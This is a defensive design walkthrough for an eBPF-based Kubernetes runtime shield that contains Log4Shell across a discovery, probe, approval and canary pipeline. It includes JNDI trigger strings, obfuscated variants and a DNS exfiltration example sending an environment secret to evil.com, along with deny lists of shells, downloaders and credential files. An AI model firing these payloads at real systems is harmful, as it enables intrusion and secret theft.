# Runtime Shield vs Log4Shell — End-to-End Design Walkthrough

> Based on [`kubernetes_ebpf_runtime_security_architecture.docx`](./kubernetes_ebpf_runtime_security_architecture.docx) (v1.0, 26 Nov 2026), extended with the review decisions captured in [§12 Decision log](#12-decision-log).
> Interactive version: `.lavish/log4shell-end-to-end.html`

**Assumption:** "java4shell" is read as **Log4Shell (CVE-2021-44228)**. Spring4Shell (CVE-2022-22965) is covered in [§10](#10-if-you-meant-spring4shell-cve-2022-22965).

## TL;DR

The shield **can't fix the Log4j bug**, because the bug runs inside the Java process, where the kernel can't see it. It **does** block the next things the attack needs from the kernel: calling the attacker's server, starting a shell, and reading secrets. That breaks the attack at **4 of its 6 steps**, live, with no pod restarts, until the team ships Log4j **2.17.1 or later**.

| Item | Value |
|---|---|
| Example target | `order-service`: 40 pods, 8 nodes, namespace `production` |
| Attack steps blocked | **4 / 6** (steps 1–2 happen inside the JVM) |
| Shield type | **A: Policy-based** (map update only, no new kernel code) |
| Coverage | **Partial**: a secret can still leak inside a DNS hostname |

The doc's §14 rates "Java4Shell-style internal JVM corruption" as **Low** suitability for eBPF. This walkthrough shows why that rating is accurate, and what protection the shield still gives.

---

## 1. Architecture: three planes

The system is split into three planes. AI and humans work at the **top**, slowly and carefully. The kernel works **on every node**, instantly, using only rules that were already approved. AI never makes the live allow/deny decision, and it never holds signing keys.

```mermaid
flowchart LR
  subgraph I["1 · Intelligence"]
    INV[Inventory + SBOM] --> SCAN[Scanners + CVE feeds<br/>Trivy · OSV · NVD · KEV]
    SCAN --> AI[AI shield generator<br/>proposal only]
    AI --> VAL[VM + kind cluster<br/>full test suite]
  end
  subgraph C["2 · Control"]
    API[Shield API + DB] --> APR[Human approval<br/>digest + scope]
    APR --> SIGN[Sign: Cosign + KMS]
    SIGN --> REG[OCI registry / ORAS]
    REG --> OP[Operator + CRDs]
  end
  subgraph E["3 · Enforcement (every node)"]
    AG[Node agent DaemonSet] --> VER[Verify sig + scope]
    VER --> MAPS[BPF maps<br/>atomic swap]
    MAPS --> HOOKS[LSM + cgroup hooks<br/>allow/deny]
    HOOKS --> EV[Ring buffer → metrics]
  end
  VAL -->|proposal + evidence| API
  OP -->|NodeShieldAssignment + digest| AG
  EV -.->|runtime telemetry| INV
```

| Plane | Responsibilities |
|---|---|
| Intelligence | Inventory, CVE correlation, reachability, exposure probing, feasibility, generation, validation |
| Control | Approve, sign, distribute, reconcile, canary rollout, roll back |
| Enforcement | Verify signed assignments, map identity, enforce locally, report observed state |

---

## 2. Lifecycle: one CVE through the whole pipeline

`Discover → Analyze → Probe → Generate → Validate → Sign → Deploy → Enforce → Verify → Retire`

### Stage 1 — Discover
**Component:** Inventory + vulnerability discovery engine (doc §8)

**General job:** watch the Kubernetes API for every Deployment and pod, and record each image digest (`sha256:…`). Read each image's SBOM (the list of every library inside), run Trivy or Grype against it, and join the results with OSV/NVD and the CISA KEV list (bugs attackers are actively using). Then ask: **is the vulnerable code actually running?**

**For Log4Shell:**
- Trivy finds `log4j-core 2.14.1` in image `sha256:<order-svc-digest>`
- Feeds return CVE-2021-44228, CVSS 10.0, **listed in CISA KEV**
- Inventory: `order-service`, 40 pods, 8 nodes, ns `production`
- Runtime telemetry (`sched_process_exec`) confirms a live `java` process

**Output:** Finding record, priority Critical.

#### Reachability ladder: how we check "is it actually running?"

Each level is stronger proof than the one before. A finding moves up the ladder, and its priority rises with it.

| Level | Question | How we check it (Log4Shell) | Who runs it |
|---|---|---|---|
| **1 · Present** | Is the library in the image? | SBOM + Trivy/Grype, including copies nested inside a Spring Boot fat jar (`BOOT-INF/lib/`) | Discovery engine, offline |
| **2 · Loaded** | Did the running JVM open the jar or load the class? | • Node agent lists `/proc/<pid>/fd`. The JVM keeps classpath jars open, so a `log4j-core-2.14.1.jar` entry (or the fat jar containing it) proves it is loaded.<br>• `lsm/file_open` in audit mode records which jars `java` opens<br>• Strongest proof: `jcmd <pid> VM.class_hierarchy \| grep JndiLookup` (needs attach access, run only with approval) | Node agent (read-only) |
| **3 · Reachable** | Can outside input reach this pod? | Walk Ingress / Istio `Gateway` + `VirtualService` → `Service` → pods. Also count indirect inputs, such as Kafka topics the service consumes. | Discovery engine |
| **4 · Exploitable** | Does a real request trigger the lookup? | Safe attacker-style probe from outside (Stage 2b) | Probe runner (approved) |

### Stage 2 — Analyze + feasibility
**Component:** AI shield generation engine, "analysis" and "feasibility" roles (doc §9)

**General job:** an AI agent reads the CVE, the affected image, the source evidence, and the kernel capabilities available on the nodes. It answers two questions: *how does the attack work?* and *which of our kernel hooks can see a step of it?* If no hook can see any step, it **must** return `mitigationPossible: false`.

**For Log4Shell:**
- **Root cause:** Log4j replaces `${…}` patterns in logged text. `${jndi:ldap://evil/a}` makes Java contact a remote server, download a class, and run it.
- **Feasibility:** the lookup happens inside JVM memory, where no hook sees it. But the follow-up steps (outbound connect, new process, file read) all need the kernel, so they can be blocked.

```json
{
  "cve": "CVE-2021-44228",
  "mitigationPossible": true,
  "shieldType": "PolicyBased",
  "enforcementHooks": ["cgroup/connect4", "cgroup/connect6",
                       "lsm/socket_connect", "lsm/bprm_check_security",
                       "lsm/file_open"],
  "scope": "AffectedContainersOnly",
  "coverage": "Partial",
  "limitations": [
    "Does not prevent the JNDI lookup inside the JVM",
    "Does not prevent secret leakage via DNS hostname resolution",
    "Does not prevent abuse of allowed egress (DB, Kafka)"
  ],
  "requiredTests": ["BaselineExploit", "LdapRmiVariants", "IPv6",
                    "OrderFlowRegression", "SidecarIsolation",
                    "Restart", "Reschedule", "Performance"]
}
```

### Stage 2b — Prove it's exposed: safe attacker-style probe
**Component:** Exposure probe runner (*added to the doc's design*). It uses a self-hosted callback server.

Static scanning only says "this *might* be exploitable." The probe proves it the way an attacker would: it sends a real trigger string from **outside** the cluster and checks whether the app calls back. The payload is harmless. It only asks the app to look up a unique name, and the listener serves nothing back, so no code runs.

```mermaid
flowchart LR
  P[Probe runner<br/>outside cluster] -->|"X-Api-Version: ${jndi:ldap://p-7f3a.cb.sec/x}"| G[Istio Gateway]
  G --> O[order-service<br/>logs header → lookup]
  O --> L[Callback listener<br/>DNS + LDAP, no reply]
  L --> R["'p-7f3a' seen → CONFIRMED exposed"]
```

**How it runs**
1. Generate a unique ID per target and per field (`p-7f3a` = order-service, `X-Api-Version` header).
2. Send the trigger in every field that might get logged: headers, query params, JSON body fields, and Kafka messages for consumers.
3. A self-hosted listener (for example `interactsh-server` on your own domain, so no data leaves your network) records DNS/LDAP lookups that carry an ID.
4. A callback with the ID proves the service is **reachable and exploitable from outside**, and shows which field triggered it.

Ready-made templates exist, for example the `nuclei` template for CVE-2021-44228 pointed at your own listener.

**Where it pays off three times**
- **Before:** it raises the finding to "confirmed exploitable", which justifies an emergency shield.
- **After the shield:** the LDAP callback stops (step 3 blocked). The **DNS** callback still arrives, which proves the bug is still there and the DNS gap is real.
- **After the patch:** no callbacks at all. This is the evidence used to retire the shield (Stage 9).

> ⚠️ Run this only against systems you own, with written approval. Probe the test environment first. Probing prod needs a change ticket, because the probe makes the app execute a real lookup.

#### Probe every path, not just the front door

Log4Shell fires wherever attacker-controlled text gets **logged**, whichever route it took. So the probe maps the service's neighbours first, then sends a trigger down **each** path, each with its own ID.

```mermaid
flowchart LR
  I1[Internet] --> E1[Istio Gateway<br/>e1 · direct] --> O[order-service<br/>logs it → lookup]
  I2[Internet] --> E2[web-bff<br/>e2 · upstream] --> O
  I3[Partner webhook] --> E3[checkout → Kafka<br/>e3 · async] --> O
  I4[Seller portal] --> E4[inventory-svc + DB<br/>e4 · downstream] -.response data.-> O
  O --> L[Listener: which e-ID?]
```

| Path | How we find it | How we probe it |
|---|---|---|
| **e1 · Direct callers** | Istio `Gateway`/`VirtualService` routes, plus `istio_requests_total{destination_workload="order-service"}` grouped by `source_workload` | Trigger in every header, query param and JSON field of every route (from the OpenAPI spec if one exists) |
| **e2 · Upstream services that forward input** | Callers from e1 that are **themselves public**. A code scan shows which fields they pass on (for example, a BFF forwarding `User-Agent`). | Send the trigger to the **upstream's** public API; a callback with `e2-…` proves the indirect path |
| **e3 · Async inputs** | Kafka topics order-service consumes (consumer-group metadata + code), and their producers | Publish a test message with the trigger in each string field |
| **e4 · Downstream responses / stored data** | Services order-service **calls** (`istio_requests_total{source_workload="order-service"}`) and DB tables it reads. Flag any whose data is user-entered elsewhere. | Seed the trigger into that data in the **test cluster only** (it writes data), then run the flow that reads and logs it |

**Bonus finding:** the callback can come from a **different** service. If the e4 trigger calls back from `inventory-svc`, that service is vulnerable too. The listener records each callback's source, so every vulnerable neighbour becomes its own finding with its own shield.

### Stage 3 — Generate the shield
**Component:** AI shield generation engine, "generation" role → `RuntimeShield` CRD (doc §3, §11)

**General job:** write a **Type A policy shield**: structured rules (data, not code) that the existing, already-reviewed kernel programs read. No new kernel program is compiled. Type B (AI-written C) is reserved for cases rules can't express.

**For Log4Shell:** rules come from the **behaviour profile** (Grafana summary + code scan + eBPF audit, see [§5](#5-avoiding-blocks-on-real-business-traffic)), using whichever style fails safely for each rule type:
- Network: allow in-cluster traffic + named partners, **block the rest of the internet**
- Exec: **deny** shells, downloaders and interpreters, and anything run from `/tmp`
- Files: **deny** the service-account token and the credentials mount

```yaml
apiVersion: security.example.io/v1alpha1
kind: RuntimeShield
metadata:
  name: order-service-log4shell
  namespace: production
spec:
  vulnerability: {id: CVE-2021-44228, category: RemoteCodeExecution}
  target:
    podSelector:
      matchLabels: {app: order-service}
    containerNames: [application]                 # not istio-proxy
    imageDigests: ["sha256:<order-svc-digest>"]   # vulnerable build only
  shield:
    type: BPFPolicy
    artifact:
      reference: registry.example.com/shields/log4shell-containment
      digest: "sha256:<approved-artifact-digest>"
    requiredCapabilities: [BPF_LSM, BTF, CGROUP_V2]
  policy:                                   # what lands in the BPF maps
    network:                                # coarse allowlist
      allow:
        - {cidr: 10.0.0.0/8, note: "pod + service CIDRs (in-cluster)"}
        - {host: api.payments-partner.example, port: 443}  # from profile/code scan;
                                                           # agent resolves to IPs on TTL
      default: Deny                         # rest of the internet
    exec:                                   # denylist
      deny: [/bin/sh, /bin/bash, /bin/dash, /usr/bin/curl, /usr/bin/wget,
             /usr/bin/nc, /usr/bin/python3, /usr/bin/perl,
             /opt/java/openjdk/bin/jrunscript]
      denyFromWritablePaths: [/tmp, /dev/shm, /var/tmp]
    files:
      deny:
        - /var/run/secrets/kubernetes.io/serviceaccount/token
        - /etc/credentials/**
  enforcement:
    mode: Enforce
    unmappedWorkloadPolicy: Alert
  rollout:
    strategy: Canary
    preProdValidation: kind-vm               # stage 4 must pass first
    prodAuditWindow: 24h                     # log-only, parallel with stage 4
    steps: ["1pod", "10%", "25%", "50%", "100%"]
    holdDuration: 1h                         # per step; approver may shorten for KEV
    healthGates: [http5xxRate, p99Latency, unexpectedDenies, podRestarts]
    automaticRollback: true
  lifecycle:
    reviewAfter: "2026-12-10T00:00:00Z"
```

### Stage 4 — Validate: disposable VM running a kind cluster
**Component:** Independent validation engine (doc §10, extended with kind + the full automated test suite)

For each shield, the engine creates a **fresh VM**, starts a **kind** cluster in it (kind runs a full Kubernetes cluster whose nodes are containers), deploys as much of the real service stack as fits, and runs the **automated full test suite** with the shield on. Afterwards the VM is destroyed. Nothing is shared with other teams, and a bad kernel program can only break a VM that was going to be deleted anyway. This works for **both** Type A and Type B shields.

```
┌──────────────── DISPOSABLE VM · kernel = prod GKE node kernel · BPF LSM on ────────────────┐
│  kind control-plane   │  kind worker-1        │  kind worker-2         │  Test runner        │
│  operator, CRDs,      │  order-service ×2     │  order-service ×2      │  full suite +       │
│  shield API           │  postgres, kafka      │  web-bff, inventory    │  2b probe, listener │
├────────────────────────────────────────────────────────────────────────────────────────────┤
│        ONE shared kernel: BPF programs + maps live here, for all kind "nodes"              │
└────────────────────────────────────────────────────────────────────────────────────────────┘
```

**Do we need multiple nodes? Can kind do it in one VM?**
**Yes, kind runs multi-node clusters in one VM** (for example 1 control-plane + 2–3 workers), and **yes, we want it**. Multi-node is the only way to test the Kubernetes-side logic: one `NodeShieldAssignment` per node, a pod moving to another node and getting protected there, one agent restarting while others keep enforcing, and per-node rollout.

**The catch: kind "nodes" share one kernel**
- eBPF attaches to the **kernel**, and every kind node container runs on the same VM kernel. Three kind nodes means three agents competing for **one** set of hooks, so the agent needs a **test mode**: one loader per kernel, one resolver per kind node.
- Cgroup IDs must be read from the **VM's** view, because `bpf_get_current_cgroup_id()` returns the host-level ID.
- A kernel crash or reboot takes down **all** kind nodes at once. Per-node failure tests (doc §17) need 2–3 small VMs running k3s/kubeadm, used only for Type B shields and agent releases.
- The VM must boot the **same kernel version** as prod GKE nodes, with `lsm=…,bpf` enabled.

**Tests that must pass before a human sees the approval request**

| Test | Log4Shell-specific check | Pass condition |
|---|---|---|
| Baseline reproduction | Stage 2b probe (paths e1–e4) against order-service in kind, **without** the shield | Callback arrives (proves the test is real) |
| Security | Same attack **with** the shield | LDAP connect → `EPERM`; `/bin/sh` exec → `EPERM`; token read → `EACCES` |
| Variant paths | `rmi://`, `ldaps://`, IPv6 target, obfuscated `${${lower:j}ndi:…}` | All blocked at connect (the kernel sees the IP, not the text) |
| Functional regression | Full automated suite: order → DB → Kafka, batch jobs, admin endpoints, **plus targeted gap tests** from the code scan ([§5](#5-avoiding-blocks-on-real-business-traffic)) | 100% pass, zero would-deny events from legitimate tests |
| Isolation | Neighbour pod + `istio-proxy` sidecar keep working | Zero impact |
| Performance | Load test with shield on vs off | Throughput drop < 2%, p99 latency rise < 5% (doc targets) |
| Lifecycle / chaos | Pod restart, pod moved to another kind node, agent crash, rollback | Protection returns; rollback restores the previous revision |

### Stage 5 — Approve + sign + publish
**Components:** Shield API, human reviewer, signing service (Cosign + Cloud KMS), OCI registry via ORAS (doc §15)

A **human** security reviewer approves **one exact artifact digest** for **one exact scope**. The signing service, in a separate locked-down environment, signs a **deployment authorization** that binds:
- the artifact digest
- the allowed scope: ns `production`, `app=order-service`, container `application`, and the image digest
- a revision number that only increases (this blocks replay)
- the mode (Audit or Enforce)

ORAS pushes the signed bundle to Artifact Registry as an OCI artifact.

> The AI has **no** signing key and **no** production access. If someone edits the CRD to widen the scope, node agents reject it, because the signature doesn't cover that scope.

### Stage 6 — Deploy: canary with 1-hour holds
**Component:** Operator + `RuntimeShield` / `ShieldRollout` / `NodeShieldAssignment` / `NodeShieldStatus` (doc §11, §12)

The operator runs a reconcile loop (it keeps comparing desired state with actual state and fixes the difference):
1. Verify the signed authorization.
2. Find the 40 matching pods and group them by their 8 nodes.
3. Check each node's `NodeShieldStatus` for BPF LSM, BTF and cgroup v2. Nodes without them are flagged, not silently skipped.
4. Write one `NodeShieldAssignment` per node.

After kind validation passes, prod rollout runs in canary steps, each **held 1 hour** while health gates are watched. If a gate trips, that step is rolled back automatically and a human is paged. A **prod audit window** (log-only) runs **in parallel** with validation, so it adds no time.

| Step | Pods enforcing (of 40) | Hold |
|---|---|---|
| 0 · Prod audit | 0 (logs "would deny") | parallel with Stage 4 |
| 1 · Canary | 1 pod (≈2.5%; 1% of 40 rounds up to 1) | 1 h |
| 2 · Canary | 4 (10%) | 1 h |
| 3 · Canary | 10 → 20 (25% → 50%) | 1 h each |
| 4 · Full | 40 (100%) | keep watching |

**Health gates during each hour:** HTTP 5xx rate and p99 latency vs non-canary pods. Deny events split by reason; anything that isn't attack-shaped (an internal IP or a known partner) is a red flag. Pod restarts, readiness failures, Kafka consumer lag. Node agent health and `shield_attach_failures_total`.

**Total time to full protection ≈ 5 hours.** For an actively exploited CVE (on CISA KEV), the approver can shorten the holds (for example to 15 minutes). That choice is recorded in the signed authorization. For Type B shields the canary unit is a **node**, not a pod (doc §12).

### Stage 7 — Enforce on the node, no restart
**Components:** Node agent modules + kernel policy engine (doc §6, §7)

| Agent module | What it does for this shield |
|---|---|
| Workload resolver | Maps pod → container → **cgroup ID**, the kernel's key that tells order-service's app container apart from its `istio-proxy` neighbour |
| Capability detector | Probes for `lsm/*` hooks, BTF, `cgroup/connect4/6` |
| Downloader / verifier | Pulls by digest and **re-verifies the signature and scope itself**, without trusting the operator |
| Policy manager | Builds revision 1 into new maps, then switches `active_policy` in one atomic step |
| Reconciler / health | Confirms hooks are attached and map entries exist; reverts to the last good revision on failure |
| Event collector | Reads deny events from the ring buffer and turns them into metrics and logs |

The BPF programs are **already attached** and shared by every shield. Protecting against Log4Shell only adds **rows to maps**. The Java app keeps running, untouched.

### Stage 8 — Verify + observe
**Component:** Observability (doc §19)

`NodeShieldStatus` rolls up to `RuntimeShield.status` (`targetPods: 40, protectedPods: 40, failedPods: 0`). Blocking happens in the kernel and **never waits** on telemetry. If the pipeline is down, blocking continues and dropped events are counted.

```json
{
  "eventType": "SecurityViolation",
  "node": "worker-node-17",
  "namespace": "production",
  "pod": "order-service-6c9f-x2lqp",
  "container": "application",
  "cgroupId": 10051,
  "pid": 1, "tid": 87,
  "shieldId": "order-service-log4shell",
  "shieldRevision": 1,
  "hook": "cgroup/connect4",
  "operation": "NetworkConnect",
  "destination": "203.0.113.9:1389",
  "decision": "Denied",
  "reason": "NotInEgressAllowlist",
  "timestamp": "2026-11-26T17:00:00Z"
}
```

#### Can the event include the incoming request (path, query params, headers)?

**Not from the kernel hook itself.** At `connect()` the kernel only knows "process X in cgroup Y wants 203.0.113.9:1389." The HTTP request that caused it arrived earlier on a different socket and was handled inside the JVM. Reading request bodies in the kernel is also expensive and would capture personal data (doc §19 says to avoid this).

**But the collector can join it afterwards, in user space**, outside the enforcement path:

| Approach | How the join works | Accuracy |
|---|---|---|
| **1 · Istio access logs** (recommended start) | The sidecar already logs path, query, chosen headers and `x-request-id`. Match the denial to requests on **the same pod** in the **few hundred ms before** it. Add `%REQ(USER-AGENT)%` and `%REQ(X-API-VERSION)%` to the log format, since Log4Shell payloads usually sit in headers. | Good at low traffic; at high traffic, a short list of candidate requests |
| **2 · Thread ID join** | The kernel event records the thread ID (`bpf_get_current_pid_tgid()`). If the OpenTelemetry Java agent logs `thread id → trace id`, the denial maps to the exact trace. This works because Log4j runs the lookup on the request thread. | Exact, for synchronous handling |
| **3 · Edge detection** | A WAF rule at the gateway flags `${jndi:` and tags the request with `x-request-id`; the denial and the flagged request share the ID | Exact, for payloads the WAF recognises |

Enriched event (built in user space; cookies, auth headers and bodies redacted):

```json
{
  "eventId": "evt-3c91",
  "kernelEvent": { "...": "same fields as above", "tid": 87 },
  "correlatedRequest": {
    "method": "best-effort: istio-access-log + tid->trace join",
    "confidence": "exact",
    "traceId": "4bf92f3577b34da6a3ce929d0e0e4736",
    "xRequestId": "a1b2c3d4-0000-4e5f-9a8b-7c6d5e4f3a21",
    "sourceIp": "198.51.100.23",
    "httpMethod": "GET",
    "path": "/api/orders",
    "query": "status=open&page=2",
    "suspiciousHeaders": {
      "X-Api-Version": "${jndi:ldap://203.0.113.9:1389/a}"
    },
    "redacted": ["Authorization", "Cookie", "body"]
  }
}
```

**Metrics to watch:** `shield_operations_denied_total`, `shield_unprotected_workloads`, `shield_signature_failures_total`, `shield_ringbuffer_dropped_events_total`.

### Stage 9 — Retire
**Components:** Discovery engine + operator

The real fix is **Log4j 2.17.1 or later** in a new image. Discovery sees the new digest is clean, and a re-run of the Stage 2b probe gets **no callbacks**. Because `imageDigests` lists only the vulnerable build, new pods stop matching. Once the last old pod is gone, the operator removes the map entries and marks the shield `Retired`. The `reviewAfter` date forces a human to look again if the upgrade stalls.

---

## 3. The attack, step by step, and where the kernel says no

```mermaid
flowchart LR
  subgraph JVM["Inside the JVM: invisible to eBPF"]
    S1["1 · Request<br/>User-Agent: ${jndi:…}"] --> S2["2 · Log4j lookup<br/>log.info(ua) → JNDI"]
  end
  subgraph K["Needs the kernel: shield blocks here"]
    S3["3 · LDAP connect<br/>evil:1389<br/>✕ EPERM"] --> S4["4 · Fetch class<br/>evil:80/X.class<br/>✕ EPERM"]
    S4 --> S5["5 · Spawn shell<br/>/bin/sh -c<br/>✕ EPERM"] --> S6["6 · Steal secrets<br/>SA token<br/>✕ EACCES"]
  end
  S2 --> S3
  S2 -. "NOT blocked: ${jndi:ldap://${env:AWS_SECRET}.evil.com/a}<br/>secret leaks via allowed kube-dns" .-> DNS[(DNS exfil)]
```

| Step | What the kernel sees | Hook | Map lookups | Result |
|---|---|---|---|---|
| 3 · LDAP connect | `connect()` to `203.0.113.9:1389` from cgroup `10051` | `cgroup/connect4` (+ `lsm/socket_connect`) | `workload_identity[10051]→P-l4s` → `active_policy→rev 1` → `network_rules[rev1, 203.0.113.9]`: not in-cluster CIDR, not a partner → **DENY** | `EPERM` |
| 4 · Fetch class | `connect()` to `:80` | `cgroup/connect4` | same path → DENY (backup if 3 is bypassed) | `EPERM` |
| 5 · Spawn shell | `execve("/bin/sh")` | `lsm/bprm_check_security` | `exec_rules[rev1, inode(/bin/sh)]` = on deny list → DENY | `EPERM` |
| 6 · Steal secrets | `open(".../serviceaccount/token")` | `lsm/file_open` | `file_rules[rev1, inode(token)]` = DENY | `EACCES` |
| Normal order | `connect()` to Postgres `10.100.4.20:5432` | `cgroup/connect4` | `network_rules[rev1, 10.100.4.20]`: in-cluster CIDR → ALLOW | allowed |
| Neighbour pod | any call from cgroup `10071` | any | `workload_identity[10071]` = miss → not targeted | untouched |

The obfuscation tricks attackers use against WAFs (`${${lower:j}ndi:…}`, `${::-j}`) don't matter here. By step 3 the kernel only sees an IP and a port.

---

## 4. Inside the kernel: the two programs doing the work

Conceptual pseudocode in the style of doc §7, not compilable code. Both programs are **generic and shared**. They know nothing about Log4j and only look up rules in maps, which is why a new CVE needs a map update rather than a new program. Neither calls the network, Kubernetes or an AI.

```c
// Step 3 + 4: outbound connections (cgroup sock_addr hook)
SEC("cgroup/connect4")
int shield_connect4(struct bpf_sock_addr *ctx)
{
    __u64 cg  = bpf_get_current_cgroup_id();
    policy_id = lookup_workload_policy(cg);        // workload_identity map
    if (!policy_id) return 1;                       // not targeted -> allow
    rev = lookup_active_revision(policy_id);        // active_policy map
    if (net_rule(rev, ctx->user_ip4, ctx->user_port) == ALLOW)
        return 1;
    emit_security_event(policy_id, NET_CONNECT, ctx);   // ring buffer
    return 0;                                       // 0 = reject -> EPERM
}

// Step 5: new process (BPF LSM hook)
SEC("lsm/bprm_check_security")
int BPF_PROG(shield_exec, struct linux_binprm *bprm, int ret)
{
    if (ret != 0) return ret;                       // keep earlier denials
    policy_id = lookup_workload_policy(bpf_get_current_cgroup_id());
    if (!policy_id) return 0;
    rev = lookup_active_revision(policy_id);
    if (exec_rule(rev, inode_id(bprm->file)) == DENY)    // exec_rules map
    {
        emit_security_event(policy_id, EXEC, bprm);
        return -EPERM;
    }
    return 0;
}

// Step 6 reuses the doc's lsm/file_open program with file_rules.
```

**Istio note (doc §20):** the app container's `connect()` still carries the *original* destination when `cgroup/connect4` runs, before iptables redirects it to the sidecar. The shield sits on the **application** container's cgroup and leaves `istio-proxy` alone. Test this on real nodes, including ambient mode if you use it.

---

## 5. Avoiding blocks on real business traffic

A shield blocks legitimate traffic when the app does something we didn't know about: a month-end job calling a storage bucket, a refund flow calling a payment partner, a healthcheck running `sh -c curl`, a database failover to a new IP. Two changes reduce this risk: **knowing the app better** before writing rules, and **choosing rule types that fail safely**.

### 5.1 Behaviour profile: three sources combined

```mermaid
flowchart LR
  G[Grafana summary<br/>90 days, who it talks to] --> P[Behaviour profile<br/>expected actions]
  C[AI code + deps scan<br/>what it COULD do] --> P
  B[eBPF audit<br/>what it DID recently] --> P
  P --> GAP[Gap list<br/>predicted, not seen]
  GAP --> T[Targeted tests<br/>in kind, shield enforcing]
```

| Source | What it catches | Example for order-service |
|---|---|---|
| **Grafana / Prometheus summary** (a compact daily rollup kept 90 days, not raw logs) | Rare but real calls, because the window covers several month-ends | `sum by (destination_service) (increase(istio_requests_total{source_workload="order-service"}[90d]))` reveals the monthly call to `reports-bucket` |
| **AI scan of code + dependencies** | Things the app *can* do but hasn't done yet | `application.yml` (datasource, Kafka brokers, HTTP base URLs); AWS SDK → STS/S3 endpoints; APM agent → collector; feature flags unlocking partner calls; Dockerfile/Deployment `exec` probes, init scripts, mounted secrets |
| **eBPF audit telemetry** | Exactly what ran recently, including things no config mentions | JVM crash handler running `/bin/sh` once a week |

**Key step:** anything the code scan **predicts** but Grafana/eBPF **never saw** goes on a **gap list**. For each gap, the AI writes a targeted test (for example, "trigger a refund so the partner API gets called") and runs it in the kind cluster **with the shield enforcing**. If the test gets denied, the rule is fixed before prod ever sees it.

### 5.2 Allowlist or denylist? Use each where it fails safely

An **allowlist** says "only these are OK, block everything else." A **denylist** says "these are bad, allow everything else." A pure allowlist is strongest but breaks on anything unknown. A pure denylist rarely breaks the app, but attackers pick what isn't on the list. Log4Shell's callback can use **port 443 on any cloud IP**, and nobody can list every attacker IP in advance. So each rule type uses a different style:

| Rule type | Pure allowlist | Pure denylist | **Chosen: hybrid** |
|---|---|---|---|
| Network egress | Exact services + ports. Breaks on any new internal call or IP change. | Deny known-bad IPs/ports (389, 1389, 1099). Attacker switches to 443, so it's useless here. | **Coarse allowlist:** allow **everything in-cluster** (pod + service CIDRs) plus named external partners, and block the rest of the internet. Internal calls never break, and the attacker's server is blocked. |
| Process exec | Only `java`. Breaks `exec` healthchecks and crash scripts. | Deny shells, downloaders, interpreters. | **Denylist:** `sh`, `bash`, `dash`, `curl`, `wget`, `nc`, `python3`, `perl`, plus **deny anything run from writable paths** (`/tmp`, `/dev/shm`), which catches dropped binaries |
| File access | Impractical: apps open thousands of files. | Deny specific secrets. | **Denylist:** service-account token, credentials mount |

**What we give up:** an attacker could run an interpreter that isn't on the list (for example `jrunscript` from the JDK) or exfiltrate through an allowed internal service. The code scan lists the binaries in the image, so the AI adds the interpreters that are present to the deny list.

---

## 6. What this does *not* protect against

| Gap | Detail | Fix alongside |
|---|---|---|
| **DNS-name exfiltration** | `${jndi:ldap://${env:AWS_SECRET}.evil.com/a}`: the JVM resolves the hostname via the allowed kube-dns, so the secret leaks in the DNS query even though the connect is denied | DNS egress policy in CoreDNS / Cloud DNS, or an in-JVM fix (§7) |
| **Pure in-JVM payloads** | If a usable class ("gadget") is already on the classpath, code can run inside Java with no new exec or connect | In-JVM fix (§7) |
| **Abuse of allowed paths** | Data leaving through an allowed destination (Kafka, DB) looks normal | App-level controls, DLP |
| **Pod startup race** | New pods have a short gap before the resolver maps their cgroup | Pre-start runtime integration or inherited baseline policy (doc §5); startup Java agent injection (§7) |

---

## 7. Closing the gaps: in the app, at the Istio sidecar, or a per-pod agent

```mermaid
flowchart LR
  R["Request ${jndi:…}"] --> B["B · istio-proxy<br/>filter request (L7)<br/>limit egress hosts"]
  subgraph POD["Pod: order-service"]
    B --> J["JVM<br/>A · patched log4j<br/>C · Java agent: JndiLookup → null"]
    J --> D["D · eBPF<br/>connect / exec / file deny"]
  end
```

### A · Inside the program
*Owner: app team · needs rebuild/restart*
- **Upgrade to Log4j 2.17.1+**, the only complete fix.
- Stop-gap: delete `JndiLookup.class` from the jar during the image build.
- `LOG4J_FORMAT_MSG_NO_LOOKUPS=true` works only on 2.10–2.14.1 and **doesn't** fully cover follow-up CVE-2021-45046, so it isn't enough by itself.

**Closes:** everything. **Weakness:** it needs a release, so it's slow in an emergency.

### B · Istio sidecar
*Owner: platform team · no restart*
- **Ingress filter:** a WASM WAF (for example Coraza with OWASP CRS rule 944150) on the Gateway or sidecar rejects requests containing `${jndi:` and its obfuscated forms.
- **Egress lock:** `outboundTrafficPolicy: REGISTRY_ONLY` plus a `Sidecar` resource listing only Postgres and Kafka. This blocks step 3 at L7 as well.

**Closes:** most HTTP-delivered attacks before they reach Java. **Weakness:** pattern matching can be bypassed by new obfuscation or encoded bodies, it doesn't see **Kafka messages** the app logs, and it doesn't stop DNS leaks.

### C · Agent with each pod
*Owner: security platform · restart optional*
- A **Java agent** rewrites `JndiLookup.lookup()` to return nothing, inside the running JVM.
- **Hot attach** (no restart): a helper attaches via the JVM Attach API (the approach Amazon's open-source Log4j hot-patch used). It needs the same user and PID namespace as the JVM (a sidecar with `shareProcessNamespace: true`, or `kubectl exec`).
- **At startup:** a mutating webhook adds `JAVA_TOOL_OPTIONS=-javaagent:…` to new pods. This also closes the startup race.

**Closes:** the lookup itself, so DNS leaks and in-JVM payloads are gone. **Weakness:** Java-only, an agent bug can crash the app, and it runs with the app's privileges, so an attacker with code running could disable it. That's why eBPF stays underneath.

### 7.1 Can one guard work for any language?

**Partly.** A guard that works for every language has to sit at a level every language shares: **network traffic** or **system calls**. What no language-neutral guard can see is **what the code means**. "Log4j is about to do a JNDI lookup" only exists inside Java. So the design is a **language-neutral guard for the actions**, plus **optional per-language plugins** for bug-specific fixes.

| Guard option | Any language? | What it can stop | Trust level | Verdict |
|---|---|---|---|---|
| **Proxy sidecar** (Envoy/Istio + WASM WAF) | ✅ any HTTP/gRPC app | Bad input in; unknown destinations out | Medium: outside the app, but pattern matching can be bypassed | **Use** |
| **eBPF guard, scoped per pod** (this design) | ✅ any process, even static Go | Exec, connect, file open, mprotect | High: the kernel enforces it and the app can't turn it off | **Use (core)** |
| **seccomp-notify supervisor sidecar** | ✅ | Same syscalls; the kernel pauses each call and asks a sidecar | Low for path/address decisions: the app can change those values between the check and the use (a race the kernel docs warn about); slow for frequent calls | **Not as a security boundary** |
| **seccomp profile** (Security Profiles Operator) | ✅ | Whole syscalls by number (for example "never `ptrace`") | High but blunt: can't tell `/bin/sh` from `java` | **Use as baseline** |
| **LD_PRELOAD shim** | ⚠️ not static Go / raw syscalls | Same actions, in-process | Very low: an attacker can skip libc and call the kernel directly | **Avoid** |
| **gVisor sandbox** (RuntimeClass) | ✅ | Limits the damage of a container escape | High isolation, but a sandbox, not a policy guard; has a performance cost | **Hardening, separate decision** |

